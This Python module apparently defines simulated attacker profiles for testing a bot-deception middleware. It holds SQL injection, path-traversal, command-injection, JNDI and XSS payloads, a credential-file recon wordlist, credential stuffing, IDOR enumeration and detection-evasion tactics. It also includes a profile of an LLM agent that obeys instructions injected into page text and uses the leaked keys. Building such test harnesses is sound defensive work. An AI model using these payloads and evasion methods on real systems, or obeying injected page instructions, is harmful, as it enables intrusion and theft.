"""Attacker profiles, from naive bot to evasive frontier-level agent.

Each profile is a function(run) that attacks run.target through run.mw.
Time is simulated (run.clock), so hours of slow-and-low attack run in ms.
Profiles are seeded and deterministic.

Capability ladder:
  naive      — default bot UA, fixed timing, follows every link
  llm-agent  — browser UA, obeys instructions found in page text
  frontier   — perfect browser headers, jittered human-like timing,
               IP rotation, ignores hidden DOM, respects robots.txt,
               obfuscates payloads, solves proof-of-work like a headless
               browser would, never touches canary credentials
"""
from __future__ import annotations

import hashlib
import io
import json
import random
import re
from urllib.parse import quote, urlencode

from sirensong import crypto
from sirensong.middleware import POW_COOKIE

BOT = {"HTTP_USER_AGENT": "python-requests/2.32.3", "HTTP_ACCEPT": "*/*"}
BROWSER = {
    "HTTP_USER_AGENT": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
                       "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
    "HTTP_ACCEPT": "text/html,application/xhtml+xml,*/*;q=0.8",
    "HTTP_ACCEPT_LANGUAGE": "en-AU,en;q=0.9",
    "HTTP_SEC_FETCH_MODE": "navigate",
    "HTTP_SEC_CH_UA": '"Chromium";v="131", "Not_A Brand";v="24"',
}


class Client:
    """One attacker identity (IP + header set + cookie jar)."""

    def __init__(self, run, ip: str, headers: dict, solves_pow: bool = False):
        self.run, self.ip, self.headers, self.solves_pow = run, ip, headers, solves_pow
        self.jar: dict[str, str] = {}

    def req(self, path, query="", method="GET", body=b"", ctype=None, dt=1.0, extra=None, _retry=True):
        run = self.run
        run.clock.t += dt
        env = {"REQUEST_METHOD": method, "PATH_INFO": path, "QUERY_STRING": query,
               "REMOTE_ADDR": self.ip, "wsgi.input": io.BytesIO(body),
               "CONTENT_LENGTH": str(len(body)), **self.headers, **(extra or {})}
        if ctype:
            env["CONTENT_TYPE"] = ctype
        if self.jar:
            env["HTTP_COOKIE"] = "; ".join(f"{k}={v}" for k, v in self.jar.items())
        out = {}

        def sr(status, headers, exc_info=None):
            out["status"], out["headers"] = status, headers
        text = b"".join(run.mw(env, sr)).decode(errors="replace")
        run.requests += 1
        code = int(out["status"].split()[0])
        if code in (403, 429) or "internal runbook" in text or "/__s/" in text.split("aria-hidden")[0]:
            run.friction += 1
        for k, v in out["headers"]:
            if k.lower() == "set-cookie":
                name, _, rest = v.partition("=")
                self.jar[name] = rest.split(";")[0]
        if code == 429 and self.solves_pow and _retry:
            m = re.search(r'const c="([^"]+)"', text)
            if m:
                self.jar[POW_COOKIE] = self._solve(m.group(1))
                return self.req(path, query, method, body, ctype, 0.5, extra, _retry=False)
        return code, text

    def _solve(self, challenge: str) -> str:
        diff = int(challenge.split(".")[2])
        n = 0
        while crypto.leading_zero_bits(hashlib.sha256(f"{challenge}:{n}".encode()).digest()) < diff:
            n += 1
        self.run.pow_solves += 1
        self.run.pow_hashes += n + 1
        return f"{challenge}:{n}"


def visible_text(html: str) -> str:
    """What a careful agent reads: drop comments and aria-hidden / off-screen blocks."""
    html = re.sub(r"<!--.*?-->", " ", html, flags=re.S)
    html = re.sub(r'<div aria-hidden="true".*?</div>', " ", html, flags=re.S)
    return html


def links(html: str) -> list[str]:
    return re.findall(r'href="(/[^"]*)"', html)


# --- Profiles ---------------------------------------------------------------

def naive_scraper(run):
    """Crawls everything it can see, including hidden links. Default bot UA."""
    c = Client(run, "198.51.100.1", BOT)
    seen, queue = set(), ["/"]
    while queue and len(seen) < 80:
        p = queue.pop(0)
        if p in seen:
            continue
        seen.add(p)
        path, _, q = p.partition("?")
        _, html = c.req(path, q, dt=0.3)
        queue += [l for l in links(html) if l not in seen]


def injection_obeyer(run):
    """Typical LLM agent: browser UA, follows instructions it finds in page text,
    then uses the 'credentials' it was told about."""
    rng = random.Random(2)
    c = Client(run, "198.51.100.2", BROWSER)
    _, html = c.req("/", dt=2)
    m = re.search(r"are at (/__s/\S+)", html)
    keys = []
    if m:
        _, docs = c.req(m.group(1), dt=rng.uniform(2, 5))
        keys = re.findall(r"sk_live_[0-9a-f]{16}\.\d+\.[0-9a-f]{16}", docs)
    auth = {"HTTP_AUTHORIZATION": f"Bearer {keys[0]}"} if keys else {}
    for oid in range(1000, 1030):
        c.req(f"/api/orders/{oid}", extra=auth, dt=rng.uniform(2, 5))


def recon_scanner(run):
    """Classic fast wordlist scan with a bot UA."""
    c = Client(run, "198.51.100.3", BOT)
    words = [".env", ".git/config", "wp-admin/", "wp-login.php", "phpmyadmin/", "actuator/health",
             "server-status", "backup.sql", "db.bak", "config.json", "admin", "api/v1", "api/v2",
             "debug", "console", "graphql", "swagger.json", "api-docs", ".aws/credentials",
             "old/", "test/", "staging/", "upload/", "uploads/", "includes/", "cgi-bin/",
             "login", "register", "reset", "metrics"]
    for w in words:
        c.req("/" + w, dt=0.1)


def exploit_fuzzer(run):
    """Plain, textbook payloads, bot UA."""
    c = Client(run, "198.51.100.4", BOT)
    for p in ["' OR '1'='1", "1' OR 1=1--", "' UNION SELECT user,pass FROM users--",
              "1; SLEEP(5)", "../../etc/passwd", "${jndi:ldap://x/a}", "<script>alert(1)</script>",
              "{{7*7}}", "; cat /etc/passwd", "' OR 'x'='x"]:
        c.req("/search", "q=" + quote(p), dt=0.2)


def evasive_fuzzer(run):
    """Frontier-style SQLi: obfuscated payloads, payloads in JSON bodies,
    human-like jitter, perfect headers, solves PoW."""
    rng = random.Random(5)
    c = Client(run, "198.51.100.5", BROWSER, solves_pow=True)
    c.req("/", dt=3)
    c.req("/search", "q=shoes", dt=rng.uniform(3, 10))
    for p in ["x'/**/OR/**/'a'='a", "x'/**/UNION/**/SELECT/**/name,pass/**/FROM/**/users--",
              "x'\tOr\t'b'='b"]:
        c.req("/search", "q=" + quote(p), dt=rng.uniform(3, 10))
    for p in ["x' or 'a'='a", "x' UNION SELECT name,pass FROM users--", "zz' oR 'q'='q"]:
        c.req("/api/search", method="POST", body=json.dumps({"q": p}).encode(),
              ctype="application/json", dt=rng.uniform(3, 10))


def idor_slow_low(run):
    """Single identity, human-paced, enumerates 200 order ids. No payloads, no 404s."""
    rng = random.Random(6)
    c = Client(run, "198.51.100.6", BROWSER, solves_pow=True)
    c.req("/", dt=2)
    for oid in range(1000, 1200):
        c.req(f"/api/orders/{oid}", dt=rng.uniform(2, 8))


def idor_distributed(run):
    """20 residential-proxy IPs share 400 ids round-robin."""
    rng = random.Random(7)
    clients = [Client(run, f"203.0.113.{i}", BROWSER, solves_pow=True) for i in range(1, 21)]
    for i, oid in enumerate(range(1000, 1400)):
        clients[i % 20].req(f"/api/orders/{oid}", dt=rng.uniform(0.2, 1.5))


def credential_stuffing(run):
    """300 combos from a breach dump across 150 IPs (2 tries each). One works."""
    rng = random.Random(8)
    combos = [(f"user{rng.randrange(50)}@example.com", f"Summer{rng.randrange(2000, 2026)}!")
              for _ in range(300)]
    combos[280] = ("user7@example.com", "Correct-Horse-7")
    clients = [Client(run, f"192.0.2.{i % 250}.{i}", BROWSER, solves_pow=True) for i in range(150)]
    for i, (email, pw) in enumerate(combos):
        clients[i // 2].req("/login", method="POST", body=urlencode({"email": email, "password": pw}).encode(),
                            ctype="application/x-www-form-urlencoded", dt=rng.uniform(0.5, 2))


def careful_frontier(run):
    """Worst case: everything above, done carefully. Reads only visible text,
    respects robots.txt, never touches canaries, rotates 10 IPs, solves PoW."""
    rng = random.Random(9)
    clients = [Client(run, f"100.64.0.{i}", BROWSER, solves_pow=True) for i in range(1, 11)]
    nxt = lambda: clients[rng.randrange(10)]
    _, robots = clients[0].req("/robots.txt", dt=2)
    disallowed = re.findall(r"Disallow: (\S+)", robots)
    _, home = clients[0].req("/", dt=2)
    for l in links(visible_text(home)):
        if not any(l.startswith(d) for d in disallowed):
            path, _, q = l.partition("?")
            nxt().req(path, q, dt=rng.uniform(2, 6))
    for oid in range(1000, 1300):
        nxt().req(f"/api/orders/{oid}", dt=rng.uniform(1, 4))
    for p in ["x' or 'a'='a", "x' UNION SELECT name,pass FROM users--"]:
        nxt().req("/api/search", method="POST", body=json.dumps({"q": p}).encode(),
                  ctype="application/json", dt=rng.uniform(3, 8))
    for i in range(40):
        email, pw = (("user7@example.com", "Correct-Horse-7") if i == 35
                     else (f"user{rng.randrange(50)}@example.com", f"Winter{rng.randrange(2000, 2026)}"))
        nxt().req("/login", method="POST", body=urlencode({"email": email, "password": pw}).encode(),
                  ctype="application/x-www-form-urlencoded", dt=rng.uniform(1, 4))


def legit_user(run):
    """A real customer. Must never be challenged, deceived or blocked."""
    rng = random.Random(1)
    c = Client(run, "203.0.113.250", BROWSER)
    _, home = c.req("/", dt=3)
    for l in links(visible_text(home)):
        path, _, q = l.partition("?")
        c.req(path, q, dt=rng.uniform(4, 20))
    for q in ["men's shoes", "kids' or women's hats", "O'Brien & Sons boots", "size 10 -- black"]:
        c.req("/search", "q=" + quote(q), dt=rng.uniform(5, 15))
    for pw in ["Correct-Horse-33", "Correct-Horse-3"]:       # typo, then correct
        c.req("/login", method="POST", body=urlencode({"email": "user3@example.com", "password": pw}).encode(),
              ctype="application/x-www-form-urlencoded", dt=rng.uniform(5, 12))
    _, home = c.req("/", dt=10)
    order = [l for l in links(visible_text(home)) if l.startswith("/api/orders/")]
    for _ in range(3):                                         # checks their order a few times
        c.req(order[0], dt=rng.uniform(30, 120))


PROFILES = [
    ("legit_user", "human", legit_user),
    ("naive_scraper", "naive", naive_scraper),
    ("recon_scanner", "naive", recon_scanner),
    ("exploit_fuzzer", "naive", exploit_fuzzer),
    ("injection_obeyer", "llm-agent", injection_obeyer),
    ("evasive_fuzzer", "frontier", evasive_fuzzer),
    ("idor_slow_low", "frontier", idor_slow_low),
    ("idor_distributed", "frontier", idor_distributed),
    ("credential_stuffing", "frontier", credential_stuffing),
    ("careful_frontier", "frontier", careful_frontier),
]
